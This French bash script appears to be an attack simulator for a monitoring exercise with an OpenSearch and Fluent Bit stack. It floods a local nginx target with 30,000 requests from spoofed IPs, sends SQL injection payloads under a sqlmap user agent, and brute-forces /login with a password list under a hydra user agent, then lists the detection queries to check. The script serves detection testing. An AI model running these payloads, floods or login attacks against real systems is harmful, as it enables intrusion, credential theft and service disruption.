#!/usr/bin/env bash
# Épreuve du feu — Groupe 5 (OpenSearch + Fluent Bit). Gille-Christ, rôle 6.
# Simule : déni de service (30 000 lignes), injection SQL, brute-force.
# Toutes les requêtes visent UNIQUEMENT la cible locale définie par BASE_URL.
set -uo pipefail

LINES=30000
PARALLEL=16
SQLI_COUNT=15
BRUTE_COUNT=40
PAUSE=1
BASE_URL=""
QUIET=0
ROOT="$(cd "$(dirname "$0")" && pwd)"

usage() {
  cat <<'EOF'
 Épreuve du feu — injection de 30 000 lignes de logs + SQLi + brute-force

Options :
  -u, --url URL         URL de la cible (défaut : $BASE_URL ou NGINX_PORT du .env ou http://localhost:8080)
  -l, --lines N         Nombre de requêtes de la phase DoS (défaut : 30000)
  -p, --parallel N      Concurrence curl (défaut : 16)
      --sqli N          Nombre de requêtes d'injection SQL (défaut : 15)
      --brute N         Nombre de tentatives de login (défaut : 40)
      --no-pause        Enchaîne les phases sans attendre
  -q, --quiet           Réduit la verbosité
  -h, --help            Affiche cette aide

Exemples :
  ./scenario.sh --lines 30000
  ./scenario.sh --lines 3000 --no-pause        # répétition rapide
  docker compose --profile attack run --rm attacker ./scenario.sh --lines 30000
EOF
}

while [ "$#" -gt 0 ]; do
  case "$1" in
    -u|--url)      BASE_URL="${2:-}"; shift 2 ;;
    -l|--lines)    LINES="${2:-}"; shift 2 ;;
    -p|--parallel) PARALLEL="${2:-}"; shift 2 ;;
    --sqli)        SQLI_COUNT="${2:-}"; shift 2 ;;
    --brute)       BRUTE_COUNT="${2:-}"; shift 2 ;;
    --no-pause)    PAUSE=0; shift ;;
    -q|--quiet)    QUIET=1; shift ;;
    -h|--help)     usage; exit 0 ;;
    *) printf 'Option inconnue : %s\n\n' "$1" >&2; usage >&2; exit 2 ;;
  esac
done

for value_name in LINES PARALLEL SQLI_COUNT BRUTE_COUNT; do
  value="${!value_name}"
  case "$value" in ''|*[!0-9]*) printf '%s doit être un entier.\n' "$value_name" >&2; exit 2 ;; esac
done
[ "$PARALLEL" -gt 0 ] || { printf -- '--parallel doit être > 0.\n' >&2; exit 2; }

if ! command -v curl >/dev/null 2>&1; then printf 'curl est requis.\n' >&2; exit 1; fi
if ! command -v xargs >/dev/null 2>&1; then printf 'xargs (findutils) est requis.\n' >&2; exit 1; fi

if [ -z "$BASE_URL" ]; then
  if [ -f "$ROOT/.env" ]; then
    PORT="$(sed -n 's/^NGINX_PORT=//p' "$ROOT/.env" | head -n 1)"
    BASE_URL="http://localhost:${PORT:-8080}"
  elif [ -f "$ROOT/../.env" ]; then
    PORT="$(sed -n 's/^NGINX_PORT=//p' "$ROOT/../.env" | head -n 1)"
    BASE_URL="http://localhost:${PORT:-8080}"
  else
    BASE_URL="http://nginx"
  fi
fi
BASE_URL="${BASE_URL%/}"

step() { printf '\n\033[1;36m▶ %s\033[0m\n' "$*"; }
info() { [ "$QUIET" -eq 1 ] || printf '  %s\n' "$*"; }
ok()   { printf '  \033[32m[OK]\033[0m   %s\n' "$*"; }
warn() { printf '  \033[33m[WARN]\033[0m %s\n' "$*"; }

TMPDIR_RUN="$(mktemp -d)"
trap 'rm -rf "$TMPDIR_RUN"' EXIT
CODES="$TMPDIR_RUN/codes.txt"
: > "$CODES"

count_codes() {
  awk '
    BEGIN { total=0; ok=0; ko=0 }
    { total++; if ($1 ~ /^2/) ok++; else ko++ }
    END { printf "%d requêtes (2xx=%d, autres=%d)\n", total, ok, ko }
  ' "$CODES"
}

valid_count() {
  awk '/^[1-5][0-9][0-9]$/ { n++ } END { print n+0 }' "$CODES"
}

send_chunk() {
  local count="$1" ip="$2" path="$3" ua="$4"
  yes "$BASE_URL$path" | head -n "$count" > "$TMPDIR_RUN/chunk.txt"
  awk '{ print "-o", "/dev/null", $0 }' "$TMPDIR_RUN/chunk.txt" \
    | xargs -r -n 75 -P "$PARALLEL" \
      curl -sS -w '%{http_code}\n' --connect-timeout 2 --max-time 6 \
      -A "$ua" -H "X-Forwarded-For: $ip" >> "$CODES" 2>/dev/null || true
}

pause() {
  if [ "$PAUSE" -eq 1 ]; then
    printf '\n  \033[33m[PAUSE]\033[0m Appuyez sur Entrée pour continuer...'
    read -r _
  fi
}

step "Phase 0/4 — Vérification de la cible"
HEALTH="$(curl -sS -o /dev/null -w '%{http_code}' --connect-timeout 3 --max-time 5 "$BASE_URL/health" 2>/dev/null || true)"
if [ -z "$HEALTH" ] || [ "$HEALTH" = 000 ]; then
  warn "Cible injoignable : $BASE_URL"
  warn "Démarrez la stack (docker compose up -d) et vérifiez NGINX_PORT dans .env."
  exit 1
fi
ok "Cible $BASE_URL joignable (/health -> $HEALTH)"
if command -v docker >/dev/null 2>&1 && [ -f "$ROOT/docker-compose.yml" ]; then
  info "État des conteneurs :"
  docker compose -f "$ROOT/docker-compose.yml" ps --format 'table {{.Service}}\t{{.Status}}' 2>/dev/null || true
fi

IPS=(
  '8.8.8.8|US' '81.2.69.142|GB' '194.25.2.129|DE' '185.220.101.5|NL'
  '103.21.244.15|SG' '177.103.15.42|BR' '41.72.148.10|ZA' '212.102.47.19|FR'
  '91.240.118.172|RU' '193.32.162.20|JP'
)
UAS=(
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15'
  'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0'
  'curl/8.5.0'
)
PATHS=(
  '/' '/index.html' '/products?search=laptop' '/products?search=test'
  '/products?search=monitoring' '/products?search=casque'
)
BRUTE_PASSWORDS=(
  password123 admin123 letmein qwerty123 12345678 welcome1
  password1 test1234 iloveyou monkey123 dragon123 sunshine
  admin1234 secret123 changeme123 password12 123456789
  qwertyuiop abc123456 P@ssw0rd1 password2026
)

step "Phase 1/4 — Déni de service : $LINES requêtes (objectif ≥ 30 000 lignes)"
URLS="$TMPDIR_RUN/urls.txt"
: > "$URLS"
BASECOUNT=$(( LINES / ${#IPS[@]} ))
REMAINDER=$(( LINES % ${#IPS[@]} ))
for index in "${!IPS[@]}"; do
  ip="${IPS[$index]%%|*}"
  share=$(( BASECOUNT + (index < REMAINDER ? 1 : 0) ))
  [ "$share" -gt 0 ] || continue
  path="${PATHS[$(( RANDOM % ${#PATHS[@]} ))]}"
  ua="${UAS[$(( RANDOM % ${#UAS[@]} ))]}"
  send_chunk "$share" "$ip" "$path" "$ua"
  info "  IP $ip : $share requêtes -> $path"
done
VALID="$(valid_count)"
if [ "$VALID" -lt "$LINES" ]; then
  MISSING=$(( LINES - VALID ))
  info "  $MISSING requêtes à relancer (connexions échouées)"
  send_chunk "$MISSING" "${IPS[0]%%|*}" "${PATHS[0]}" "${UAS[0]}"
fi
FINAL_VALID="$(valid_count)"
ok "DoS terminé : $FINAL_VALID codes HTTP valides, soit $FINAL_VALID lignes attendues dans access.json"
info "  Détail : $(count_codes)"
info "Vérification du volume dans Nginx :"
if command -v docker >/dev/null 2>&1 && docker compose -f "$ROOT/docker-compose.yml" ps nginx >/dev/null 2>&1; then
  docker compose -f "$ROOT/docker-compose.yml" exec -T nginx sh -c 'wc -l < /var/log/nginx/access.json' 2>/dev/null || true
fi
pause

step "Phase 2/4 — Injection SQL (motifs visibles dans OpenSearch)"
SQLI_PAYLOADS=(
  "%27%20OR%201=1--"
  "%27%20UNION%20SELECT%20username,password%20FROM%20users--"
  "%27%20UNION%20SELECT%20NULL,NULL--"
  "1%27%20AND%20SLEEP(5)--"
  "1%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables--"
  "admin%27%20OR%201=1%20LIMIT%201--"
)
for ((i = 0; i < SQLI_COUNT; i++)); do
  payload="${SQLI_PAYLOADS[$(( i % ${#SQLI_PAYLOADS[@]} ))]}"
  ip="${IPS[$(( i % ${#IPS[@]} ))]}"
  ip="${ip%%|*}"
  if [ $(( i % 3 )) -eq 0 ]; then
    ua='sqlmap/1.7.11#stable (https://sqlmap.org)'
  else
    ua="${UAS[$(( i % ${#UAS[@]} ))]}"
  fi
  code="$(curl -sS -o /dev/null -w '%{http_code}' --connect-timeout 2 --max-time 8 \
    -A "$ua" -H "X-Forwarded-For: $ip" \
    "$BASE_URL/products?search=$payload" 2>/dev/null || true)"
  printf '%s\n' "${code:-000}" >> "$CODES"
done
if curl --help all 2>/dev/null | grep -q -- '--request-target'; then
  code="$(curl -sS -o /dev/null -w '%{http_code}' --connect-timeout 2 --max-time 8 \
    -A 'sqlmap/1.7.11#stable (https://sqlmap.org)' -H "X-Forwarded-For: 185.220.101.5" \
    --request-target "/products?search=' OR 1=1--" "$BASE_URL/" 2>/dev/null || true)"
  printf '%s\n' "${code:-000}" >> "$CODES"
  info "  Requête avec espace littéral envoyée pour le motif exact : OR 1=1 (réponse 400 attendue)"
fi
ok "SQLi terminée : $(count_codes)"
info "  Motifs injectés : OR 1=1, UNION SELECT, SLEEP(5), information_schema, UA sqlmap"
pause

step "Phase 3/4 — Brute-force sur /login ($BRUTE_COUNT tentatives, IP unique)"
ATTACKER_IP='185.220.101.5'
for ((i = 0; i < BRUTE_COUNT; i++)); do
  password="${BRUTE_PASSWORDS[$(( i % ${#BRUTE_PASSWORDS[@]} ))]}"
  code="$(curl -sS -o /dev/null -w '%{http_code}' --connect-timeout 2 --max-time 5 \
    -H 'Content-Type: application/json' -H "X-Forwarded-For: $ATTACKER_IP" \
    -A 'hydra/9.5' -X POST \
    --data "{\"username\":\"admin\",\"password\":\"$password\"}" \
    "$BASE_URL/login" 2>/dev/null || true)"
  printf '%s\n' "${code:-000}" >> "$CODES"
done
ok "Brute-force terminé : $(count_codes)"
info "  IP source simulée : $ATTACKER_IP (seuil SEC-02 : > 20 statuts 401 en 1 min)"
pause

step "Phase 4/4 — Où vérifier la détection"
printf '  \033[1mDashboards\033[0m  : http://localhost:5601 -> Discover, index nginx-access-* (ou logs-*)'
printf '\n'
printf '  Recherches utiles :\n'
printf '    uri: *UNION* or uri: *SLEEP* or uri: *information_schema* or user_agent: *sqlmap*\n'
printf '    query: *UNION* or query: *SLEEP* or query: *information_schema* or user_agent: *sqlmap*\n'
printf '    event: login_failed\n'
printf '    uri: "/login" and status: 401\n'
printf '    (top 5 client_ip sur la dernière minute) -> pic de volume\n'
printf '  \033[1mAlertes\033[0m    : http://localhost:8025 (Mailpit) et le salon Discord\n'
printf '  \033[1mRésultat\033[0m   : %s\n' "$(count_codes)"
printf '\n'
ok "Épreuve du feu terminée. Capturez les preuves (voir attacker/EPREUVE_DU_FEU.md)."
exit 0
